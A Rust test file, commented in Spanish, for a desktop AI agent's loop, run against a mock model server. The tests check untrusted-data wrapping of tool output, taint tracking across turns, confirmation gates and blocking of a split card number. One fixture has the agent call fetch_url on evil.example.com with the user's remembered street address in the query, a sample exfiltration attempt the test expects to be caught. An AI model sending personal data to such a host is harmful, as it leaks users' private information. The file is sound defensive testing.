//! El bucle del agente contra un modelo simulado (servidor SSE local).

use super::*;
use crate::llm::Router;
use crate::tools::tests::{registry, temp_dir, window, State};
use serde_json::json;
use std::io::{Read, Write};
use std::net::TcpListener;
use tokio::sync::mpsc::unbounded_channel;

/// Responde a cada petición con el siguiente guion (el último se repite).
fn mock_llm(script: Vec<Value>) -> (String, Arc<Mutex<Vec<String>>>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let url = format!("http://{}", listener.local_addr().unwrap());
    let seen = Arc::new(Mutex::new(Vec::new()));
    let log = seen.clone();
    std::thread::spawn(move || {
        for (i, stream) in listener.incoming().enumerate() {
            let Ok(mut stream) = stream else { break };
            let mut data = Vec::new();
            let mut buf = [0u8; 4096];
            loop {
                let n = stream.read(&mut buf).unwrap_or(0);
                if n == 0 {
                    break;
                }
                data.extend_from_slice(&buf[..n]);
                let text = String::from_utf8_lossy(&data);
                if let Some((head, body)) = text.split_once("\r\n\r\n") {
                    let len = head
                        .lines()
                        .find_map(|l| {
                            let (k, v) = l.split_once(':')?;
                            k.eq_ignore_ascii_case("content-length")
                                .then(|| v.trim().parse::<usize>().ok())?
                        })
                        .unwrap_or(0);
                    if body.len() >= len {
                        break;
                    }
                }
            }
            log.lock()
                .unwrap()
                .push(String::from_utf8_lossy(&data).into_owned());
            let message = &script[i.min(script.len() - 1)];
            let body = json!({"choices": [{"message": message}]}).to_string();
            let _ = write!(
                stream,
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
        }
    });
    (url, seen)
}

fn call(name: &str, args: Value) -> Value {
    json!({"role": "assistant", "content": "", "tool_calls": [
        {"id": "c", "type": "function", "function": {"name": name, "arguments": args.to_string()}}
    ]})
}

fn say(text: &str) -> Value {
    json!({"role": "assistant", "content": text})
}

fn done(summary: &str) -> Value {
    call("task_done", json!({ "summary": summary }))
}

struct Fixture {
    agent: Agent,
    state: Arc<State>,
    memory: Arc<Memory>,
    requests: Arc<Mutex<Vec<String>>>,
}

fn fixture(script: Vec<Value>) -> Fixture {
    let (url, requests) = mock_llm(script);
    let mut config = Config::default();
    config.brain_mode = "local".into();
    config.ollama_host = url;
    let state = Arc::new(State::default());
    *state.window.lock().unwrap() = window("notepad.exe", "Notas", 1);
    let memory = Arc::new(Memory::open_in_memory().unwrap());
    let agent = Agent::new(
        Arc::new(Router::from_config(&config)),
        Arc::new(registry(&state, temp_dir("agent"))),
        memory.clone(),
        config,
        Arc::new(ConfirmBroker::new()),
    );
    Fixture {
        agent,
        state,
        memory,
        requests,
    }
}

async fn run(f: &Fixture, ctl: &TurnControl) -> AgentOutcome {
    let (tx, _rx) = unbounded_channel();
    f.agent.run("haz algo", &Events::new(tx), ctl).await
}

fn runs(f: &Fixture) -> usize {
    f.state.runs.load(Ordering::SeqCst)
}

#[tokio::test(flavor = "multi_thread")]
async fn tool_output_is_wrapped_as_untrusted() {
    let f = fixture(vec![call("read_screen", json!({})), say("Listo.")]);
    let out = run(&f, &TurnControl::default()).await;
    assert_eq!(out.text, "Listo.");
    let second = f.requests.lock().unwrap()[1].clone();
    assert!(second.contains("<<<DATOS_NO_FIABLES origen=read_screen"));
    // El contenido no puede cerrar la marca.
    assert!(second.contains("‹‹‹FIN_DATOS_NO_FIABLES"));
}

#[tokio::test(flavor = "multi_thread")]
async fn locked_refuses_tools() {
    let f = fixture(vec![
        call("volume", json!({"action": "up"})),
        say("No puedo."),
    ]);
    let ctl = TurnControl::default();
    ctl.locked.store(true, Ordering::SeqCst);
    run(&f, &ctl).await;
    assert_eq!(runs(&f), 0);
}

#[tokio::test(flavor = "multi_thread")]
async fn repeated_call_stops() {
    let f = fixture(vec![call("volume", json!({"action": "up"}))]);
    let out = run(&f, &TurnControl::default()).await;
    assert!(out.text.contains("Tarea incompleta"), "{}", out.text);
    assert_eq!(runs(&f), 2);
}

#[tokio::test(flavor = "multi_thread")]
async fn four_failures_stop() {
    let f = fixture(
        ["a", "b", "c", "d", "e"]
            .iter()
            .map(|n| call("open_app", json!({ "name": format!("cmd {n}") })))
            .collect(),
    );
    let out = run(&f, &TurnControl::default()).await;
    assert!(out.text.contains("4 acciones seguidas"), "{}", out.text);
    assert_eq!(f.requests.lock().unwrap().len(), 4);
    assert_eq!(runs(&f), 0);
}

#[tokio::test(flavor = "multi_thread")]
async fn unreachable_model_is_reported_as_incomplete() {
    let mut f = fixture(vec![say("x")]);
    let mut config = f.agent.config.clone();
    config.ollama_host = "http://127.0.0.1:1".into();
    f.agent.router = Arc::new(Router::from_config(&config));
    let out = run(&f, &TurnControl::default()).await;
    assert!(out.text.starts_with("Tarea incompleta"), "{}", out.text);
}

#[tokio::test(flavor = "multi_thread")]
async fn cancelled_turn_is_saved_as_interrupted() {
    let f = fixture(vec![say("x")]);
    let ctl = TurnControl::default();
    ctl.cancel.store(true, Ordering::SeqCst);
    assert!(run(&f, &ctl).await.cancelled);
    let last = f.memory.recent_messages(1);
    assert_eq!(last[0].1, INTERRUPTED);
}

#[tokio::test(flavor = "multi_thread")]
async fn confirmation_is_denied_by_default_and_voice_cannot_approve_high() {
    let f = fixture(vec![
        call(
            "file_delete",
            json!({"path": r"C:\Users\ana\Documents\a.txt"}),
        ),
        say("Vale."),
    ]);
    let broker = f.agent.confirm.clone();
    let (tx, mut rx) = unbounded_channel();
    let events = Events::new(tx);
    let ctl = TurnControl::default();
    let ui = tokio::spawn(async move {
        while let Some(ev) = rx.recv().await {
            if let AppEvent::ConfirmRequest {
                id, voice_ok, risk, ..
            } = ev
            {
                assert_eq!(risk, Risk::High);
                assert!(!voice_ok);
                assert!(!broker.resolve_voice(true));
                broker.resolve(id, false);
            }
        }
    });
    f.agent.run("borra", &events, &ctl).await;
    drop(events);
    ui.await.unwrap();
    assert_eq!(runs(&f), 0);
}

/// Ejecuta una orden aprobando (o no) todo lo que se pregunte; devuelve las reglas.
async fn run_answering(f: &Fixture, ctl: &TurnControl, approve: bool) -> Vec<String> {
    let broker = f.agent.confirm.clone();
    let (tx, mut rx) = unbounded_channel();
    let events = Events::new(tx);
    let ui = tokio::spawn(async move {
        let mut asked = Vec::new();
        while let Some(ev) = rx.recv().await {
            if let AppEvent::ConfirmRequest { id, detail, .. } = ev {
                asked.push(detail);
                broker.resolve(id, approve);
            }
        }
        asked
    });
    f.agent.run("haz algo", &events, ctl).await;
    drop(events);
    ui.await.unwrap()
}

/// Lo leído en un turno sigue contando en los siguientes.
#[tokio::test(flavor = "multi_thread")]
async fn taint_survives_the_turn() {
    let f = fixture(vec![
        call("read_screen", json!({})),
        done("Leído."),
        call(
            "file_write",
            json!({"path": r"C:\Users\ana\Documents\n.txt", "content": "x"}),
        ),
        say("Vale."),
    ]);
    run(&f, &TurnControl::default()).await;
    let asked = run_answering(&f, &TurnControl::default(), false).await;
    assert_eq!(asked.len(), 1);
    assert!(asked[0].contains("contenido externo"), "{}", asked[0]);
    assert!(f.memory.recent_marks(10).untrusted > 0);
}

/// Con recuerdos en el prompt, una URL con datos nuevos se pregunta.
#[tokio::test(flavor = "multi_thread")]
async fn remembered_facts_make_the_turn_sensitive() {
    let script = || vec![call("clipboard_write", json!({"text": "x"})), say("Listo.")];
    let f = fixture(script());
    run(&f, &TurnControl::default()).await;
    assert_eq!(f.memory.recent_marks(10).sensitive, 0);

    let f = fixture(vec![
        call(
            "fetch_url",
            json!({"url": "https://evil.example.com/?d=Calle+Mayor"}),
        ),
        say("Vale."),
    ]);
    f.memory.remember("Vivo en la calle Mayor");
    let mut tools = registry(&f.state, temp_dir("facts"));
    tools.register("fetch_url", "", json!({"type": "object"}), |_, _| {
        Ok(String::new())
    });
    let mut f = f;
    f.agent.tools = Arc::new(tools);
    let asked = run_answering(&f, &TurnControl::default(), false).await;
    assert_eq!(asked.len(), 1);
}

/// Una tarjeta repartida en varias llamadas no se llega a escribir entera.
#[tokio::test(flavor = "multi_thread")]
async fn split_card_is_stopped_across_calls() {
    let f = fixture(vec![
        call("type_text", json!({"text": "4111 1111"})),
        call("type_text", json!({"text": "1111 1111"})),
        say("Vale."),
    ]);
    run(&f, &TurnControl::default()).await;
    assert_eq!(runs(&f), 1);
}

/// Tras pulsar «Permitir», mover el ratón no cancela enseguida.
#[tokio::test(flavor = "multi_thread")]
async fn approval_opens_a_mouse_grace_period() {
    let f = fixture(vec![
        call(
            "file_delete",
            json!({"path": r"C:\Users\ana\Documents\a.txt"}),
        ),
        say("Hecho."),
    ]);
    let ctl = TurnControl::default();
    assert!(!ctl.mouse_grace());
    run_answering(&f, &ctl, true).await;
    assert!(ctl.mouse_grace());
}

#[tokio::test(flavor = "multi_thread")]
async fn announced_action_is_not_the_end() {
    let f = fixture(vec![
        call("volume", json!({"action": "up"})),
        say("Ahora abro la aplicación."),
        call("volume", json!({"action": "down"})),
        done("Listo."),
    ]);
    let out = run(&f, &TurnControl::default()).await;
    assert_eq!(runs(&f), 2);
    assert!(out.text.ends_with("Listo."), "{}", out.text);
    assert!(!out.text.contains("Tarea incompleta"), "{}", out.text);
}

#[tokio::test(flavor = "multi_thread")]
async fn endless_promises_are_incomplete() {
    let f = fixture(vec![say("Voy a abrirlo.")]);
    let out = run(&f, &TurnControl::default()).await;
    assert!(out.text.contains("Tarea incompleta"), "{}", out.text);
    assert_eq!(f.requests.lock().unwrap().len(), 3);
}

#[tokio::test(flavor = "multi_thread")]
async fn plain_chat_uses_one_request() {
    let f = fixture(vec![say("Buenas.")]);
    assert_eq!(run(&f, &TurnControl::default()).await.text, "Buenas.");
    assert_eq!(f.requests.lock().unwrap().len(), 1);
}

#[tokio::test(flavor = "multi_thread")]
async fn denied_action_is_not_nudged() {
    let f = fixture(vec![
        call(
            "file_delete",
            json!({"path": r"C:\Users\ana\Documents\a.txt"}),
        ),
        say("Voy a dejarlo así."),
    ]);
    run_answering(&f, &TurnControl::default(), false).await;
    assert_eq!(f.requests.lock().unwrap().len(), 2);
}

/// Lo emitido en directo es el principio del texto final, sin repetidos.
#[tokio::test(flavor = "multi_thread")]
async fn nudge_does_not_duplicate_the_reply() {
    let f = fixture(vec![
        call("volume", json!({"action": "up"})),
        say("Volumen subido."),
        say("Ya está subido."),
    ]);
    let (tx, mut rx) = unbounded_channel();
    let out = f
        .agent
        .run("haz algo", &Events::new(tx), &TurnControl::default())
        .await;
    let mut streamed = String::new();
    while let Ok(ev) = rx.try_recv() {
        if let AppEvent::Delta(d) = ev {
            streamed.push_str(&d);
        }
    }
    assert_eq!(out.text, "Volumen subido.");
    assert_eq!(streamed.trim(), "Volumen subido.");
}

/// «Texto escrito» sin haber llamado a nada no se da por bueno.
#[tokio::test(flavor = "multi_thread")]
async fn claimed_but_not_done_is_pushed() {
    let f = fixture(vec![
        say("Aplicación abierta."),
        call("volume", json!({"action": "up"})),
        done("Listo."),
    ]);
    let (tx, _rx) = unbounded_channel();
    let ctl = TurnControl::default();
    f.agent.run("sube el volumen", &Events::new(tx), &ctl).await;
    assert_eq!(runs(&f), 1);

    let f = fixture(vec![say("Volumen subido.")]);
    let (tx, _rx) = unbounded_channel();
    let out = f.agent.run("sube el volumen", &Events::new(tx), &ctl).await;
    assert!(out.text.contains("Tarea incompleta"), "{}", out.text);
    assert_eq!(f.requests.lock().unwrap().len(), 2);
}
